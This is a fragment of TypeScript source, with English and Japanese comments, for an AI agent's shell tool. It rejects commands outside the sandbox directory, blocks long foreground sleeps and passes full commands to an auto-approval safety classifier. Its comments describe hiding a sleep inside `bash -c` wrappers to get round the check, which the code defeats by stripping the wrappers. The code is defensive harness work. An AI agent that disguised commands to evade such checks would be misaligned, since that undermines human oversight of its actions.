          return `Directory '${params.directory}' must be an existing directory inside the execution sandbox workspace.`;
        }
      }
    }
    // Sleep interception: block sleep >= 2s in foreground, suggest Monitor.
    // Strip shell wrappers first so `bash -c 'sleep 5'` / `sh -c '...'` etc.
    // cannot route around the check by hiding the foreground sleep inside a
    // `-c` script. This matches every other sensitive check in this file
    // (directory, read-only, command-root extraction, etc.).
    // sleep の阻止: フォアグラウンドでの 2 秒以上の sleep をブロックし、Monitor を勧める。先にシェルラッパーを取り除くので、
    // `bash -c 'sleep 5'` / `sh -c '...'` などでフォアグラウンドの sleep を `-c` スクリプト内に隠してチェックを
    // 回避することはできない。これはこのファイル内の他のすべての重要なチェック（directory、読み取り専用、コマンドルートの
    // 抽出など）と同じ方針である。
    if (!params.is_background) {
      const sleepPattern = detectBlockedSleepPatternDetails(strippedCommand);
      if (sleepPattern !== null) {
        const intentionalSleepGuidance =
          sleepPattern.intentionalSleepRejection ??
          (sleepPattern.isStandalone
            ? 'If you genuinely need a standalone delay (rate limiting, deliberate pacing), ' +
              'add a trailing comment like `# intentional-sleep: wait for MCP rate limit reset` (up to 10 minutes).'
            : 'Split into two calls: first `sleep N # intentional-sleep: <reason>` (standalone), then the follow-up command.');
        return (
          `Blocked: ${sleepPattern.description}. ` +
          'Run blocking commands in the background with is_background: true. ' +
          'For streaming events (watching logs, polling APIs), use the Monitor tool. ' +
          intentionalSleepGuidance
        );
      }
    }
    return null;
  }

  // 【補足】検証済みパラメータから 1 回分の実行オブジェクトを生成する（基底クラスの build() から呼ばれる）。
  protected createInvocation(
    params: ShellToolParams,
  ): ToolInvocation<ShellToolParams, ToolResult> {
    return new ShellToolInvocation(this.config, params);
  }

  // 【補足】AUTO 承認モードの自動分類器（安全かどうかを判定する仕組み）に渡す入力を作る。
  override toAutoClassifierInput(
    params: ShellToolParams,
  ): Record<string, unknown> {
    // The full command is required for safety classification — do not redact.
    // 安全性の分類にはコマンド全体が必要 — 伏せ字にしてはならない。
    return {
      command: params.command,
      cwd: params.directory ?? this.config.getTargetDir(),
    };
  }
}
